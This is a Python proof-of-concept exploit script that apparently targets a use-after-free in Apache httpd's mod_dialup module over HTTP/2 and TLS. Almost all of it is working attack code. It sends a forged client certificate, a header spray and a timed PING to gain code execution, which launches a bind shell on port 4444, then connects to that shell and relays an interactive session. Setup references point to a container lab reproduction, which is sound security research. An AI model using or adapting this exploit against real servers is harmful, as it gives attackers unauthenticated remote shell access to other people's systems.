#!/usr/bin/env python3
"""Unauthenticated RCE -> interactive shell for the stock mod_dialup
SUSPENDED-request UAF (httpd 2.4.71, event MPM, h2 + TLS).

The client certificate carries a fake request_rec/filter chain in a custom
extension.  The UAF makes mod_dialup call ap_finalize_request_protocol() on
the forged request, pivoting through JOP/ROP to system("python3
/opt/poc/shell.py").  That script starts a bind shell on 0.0.0.0:4444 inside
the container; run.sh publishes it on 127.0.0.1:4444.  After triggering the
exploit this client connects to the bind shell and relays stdin/stdout.

Usage:
    python3 poc.py --target 127.0.0.1:8443
    python3 poc.py --target https://127.0.0.1:8443 [--shell-port 4444]
"""
import argparse
import os
import select
import socket
import ssl
import sys
import time
from pathlib import Path

try:
    import h2.config
    import h2.connection
except ModuleNotFoundError:
    sys.stderr.write(
        "poc.py requires the 'h2' package.\n"
        "  Install it in the active Python: python3 -m pip install h2\n"
        "  or run with a Python that has h2, e.g. /usr/bin/python3\n")
    raise SystemExit(1)

# Payload copy address in the reproduction image (see poc/gen_payload.py).
E = bytes.fromhex("f4a87d555555")

REPO = Path(__file__).resolve().parents[1]
DEFAULT_CERT = REPO / "client-certs" / "c4.crt"
DEFAULT_KEY = REPO / "client-certs" / "c4.key"


def parse_target(target):
    t = target.strip()
    if "://" in t:
        t = t.split("://", 1)[1]
    t = t.split("/", 1)[0]
    if t.count(":") == 1:
        host, port = t.rsplit(":", 1)
        return host, int(port)
    return t, 8443


def tls_h2(host, port, cert, key):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.set_alpn_protocols(["h2"])
    ctx.load_cert_chain(str(cert), str(key))
    raw = socket.create_connection((host, port), timeout=5)
    sock = ctx.wrap_socket(raw, server_hostname="lab.local")
    cfg = h2.config.H2Configuration(client_side=True, header_encoding=None,
                                    validate_outbound_headers=False)
    conn = h2.connection.H2Connection(config=cfg)
    conn.initiate_connection()
    sock.sendall(conn.data_to_send())
    return sock, conn


def connect_shell(host, port, wait):
    deadline = time.time() + wait
    while time.time() < deadline:
        try:
            s = socket.create_connection((host, port), timeout=1.0)
            s.settimeout(1.0)
            try:
                probe = s.recv(1, socket.MSG_PEEK)
            except socket.timeout:
                probe = None
            if probe == b"":
                # Docker's port proxy accepted before the container listener
                # was up; the backend is gone. Retry.
                s.close()
                time.sleep(0.25)
                continue
            s.settimeout(None)
            return s
        except OSError:
            time.sleep(0.25)
    return None


def relay_shell(shell):
    print("[+] shell connected; type commands, Ctrl-D / exit to quit",
          flush=True)
    stdin_open = True
    try:
        while True:
            rlist = [shell] + ([sys.stdin] if stdin_open else [])
            readable, _, _ = select.select(rlist, [], [], 5.0)
            if not readable:
                if not stdin_open:
                    break
                continue
            if stdin_open and sys.stdin in readable:
                data = os.read(sys.stdin.fileno(), 4096)
                if not data:
                    stdin_open = False
                    try:
                        shell.sendall(b"exit\n")
                    except OSError:
                        pass
                else:
                    shell.sendall(data)
            if shell in readable:
                data = shell.recv(4096)
                if not data:
                    print("\n[+] shell closed", flush=True)
                    break
                sys.stdout.buffer.write(data)
                sys.stdout.buffer.flush()
    except (OSError, KeyboardInterrupt):
        pass
    finally:
        try:
            shell.close()
        except OSError:
            pass


def main():
    ap = argparse.ArgumentParser(
        description="mod_dialup SUSPENDED UAF -> unauthenticated shell")
    ap.add_argument("--target", required=True,
                    help="target host[:port] or https://host:port")
    ap.add_argument("--cert", default=str(DEFAULT_CERT),
                    help="client certificate with the RCE payload extension")
    ap.add_argument("--key", default=str(DEFAULT_KEY),
                    help="client certificate private key")
    ap.add_argument("--e", default=E.hex(),
                    help="6-byte payload pointer as hex")
    ap.add_argument("--path", default="/slow.txt")
    ap.add_argument("--spray-path", default="/index.html")
    ap.add_argument("--vpad", type=int, default=3608)
    ap.add_argument("--tile", type=int, default=1000)
    ap.add_argument("--gap", type=float, default=0.4)
    ap.add_argument("--ping-at", type=float, default=3.0)
    ap.add_argument("--shell-host", default=None,
                    help="host for the bind shell (default: target host)")
    ap.add_argument("--shell-port", type=int, default=4444)
    ap.add_argument("--shell-delay", type=float, default=1.2,
                    help="seconds after the PING before connecting to the shell")
    ap.add_argument("--shell-wait", type=float, default=12.0,
                    help="seconds to wait for the bind shell to come up")
    ap.add_argument("--no-shell", action="store_true",
                    help="only trigger the exploit, do not connect")
    args = ap.parse_args()

    ebytes = bytes.fromhex(args.e)
    if len(ebytes) != 6:
        ap.error("--e must be 6 bytes of hex")
    host, port = parse_target(args.target)
    shell_host = args.shell_host or host

    for p in (args.cert, args.key):
        if not os.path.exists(p):
            ap.error("missing %s (run ./run.sh once to export client-certs/)" % p)

    print("[*] target %s:%d, payload E=%s" % (host, port, args.e), flush=True)
    sock, conn = tls_h2(host, port, args.cert, args.key)

    # Stage 1: SUSPENDED request, v-pad positions the freed baton.
    sid1 = conn.get_next_available_stream_id()
    vhdrs = [(b":method", b"GET"), (b":path", args.path.encode()),
             (b":scheme", b"https"), (b":authority", b"lab.local"),
             (b"user-agent", b"dialup-rce-victim")]
    if args.vpad > 0:
        vhdrs.append((b"v-pad", b"V" * args.vpad))
    conn.send_headers(sid1, vhdrs, end_stream=True)
    sock.sendall(conn.data_to_send())
    print("[*] victim sent", flush=True)

    # Stage 2: tiling spray reclaims the freed baton.
    time.sleep(args.gap)
    hdrs = [(b":method", b"GET"), (b":path", args.spray_path.encode()),
            (b":scheme", b"https"), (b":authority", b"lab.local"),
            (b"user-agent", b"dialup-rce-spray")]
    for i in range(args.tile):
        hdrs.append((b"x%03d" % i, ebytes))
    sid3 = conn.get_next_available_stream_id()
    conn.send_headers(sid3, hdrs, end_stream=True)
    sock.sendall(conn.data_to_send())
    print("[*] spray sent (%d headers)" % args.tile, flush=True)

    # Stage 3: H2StreamTimeout=2 resets the suspended stream; the PING wakes
    # the worker so the timed callback runs against the reclaimed baton.
    time.sleep(max(0.0, args.ping_at - args.gap))
    try:
        conn.ping(b"zzzzzzzz")
        sock.sendall(conn.data_to_send())
        print("[*] ping sent", flush=True)
    except OSError as exc:
        print("[!] ping failed: %s" % exc, flush=True)

    if args.no_shell:
        time.sleep(5.0)
        sock.close()
        print("[*] exploit sent (--no-shell)", flush=True)
        return

    # Stage 4: callback runs -> system("python3 /opt/poc/shell.py") ->
    # bind shell on :4444.  Keep the h2 connection open while relaying.
    if args.shell_delay > 0:
        time.sleep(args.shell_delay)
    print("[*] waiting for bind shell on %s:%d ..." %
          (shell_host, args.shell_port), flush=True)
    shell = connect_shell(shell_host, args.shell_port, args.shell_wait)
    if shell is None:
        print("[-] bind shell did not appear; check the container log:", flush=True)
        print("    docker logs --tail 40 %s" % os.environ.get("NAME",
              "httpd-dialup-rce"), flush=True)
        sock.close()
        sys.exit(1)
    relay_shell(shell)
    try:
        sock.close()
    except OSError:
        pass


if __name__ == "__main__":
    main()
